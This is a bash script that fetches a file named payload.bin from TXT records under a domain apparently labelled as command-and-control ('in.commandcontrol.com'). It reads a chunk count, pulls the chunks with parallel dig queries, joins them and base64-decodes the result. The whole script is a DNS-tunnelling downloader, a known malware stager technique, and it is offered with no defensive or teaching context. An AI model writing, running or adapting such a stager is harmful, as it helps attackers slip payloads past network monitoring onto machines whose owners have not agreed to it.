#!/bin/bash

# Variables
SUBDOMAIN="in.commandcontrol.com"
OUTPUT_FILE="payload.bin"
PARALLEL=10
CHUNK_DIR=$(mktemp -d)

# Query total number of chunks from the server
TOTAL=$(dig +short "count.${SUBDOMAIN}" TXT | tr -d '"')
if ! [[ "$TOTAL" =~ ^[0-9]+$ ]]; then
    echo "Error: could not retrieve chunk count (got: $TOTAL)"
    rm -rf "$CHUNK_DIR"
    exit 1
fi
echo "Total chunks to retrieve: $TOTAL"

# Fetch one chunk and save it to a file named by its index
fetch_chunk() {
    local idx=$1
    local record="${idx}.${SUBDOMAIN}"
    local response
    response=$(dig +short "$record" TXT | tr -d '"')
    echo "$response" > "${CHUNK_DIR}/${idx}"
}
export -f fetch_chunk
export SUBDOMAIN CHUNK_DIR

# Fire parallel queries in batches
done_count=0
for ((start=0; start<TOTAL; start+=PARALLEL)); do
    batch_end=$((start + PARALLEL))
    if ((batch_end > TOTAL)); then
        batch_end=$TOTAL
    fi

    # Launch batch in parallel
    for ((i=start; i<batch_end; i++)); do
        fetch_chunk "$i" &
    done
    wait

    # Report progress
    done_count=$batch_end
    echo "Retrieved chunks ${done_count}/${TOTAL}"
done

# Concatenate chunks in order and decode
RESULT=""
for ((i=0; i<TOTAL; i++)); do
    RESULT+=$(cat "${CHUNK_DIR}/${i}")
done

echo "$RESULT" | base64 -d > "$OUTPUT_FILE"

# Cleanup
rm -rf "$CHUNK_DIR"
echo "Data written to $OUTPUT_FILE"
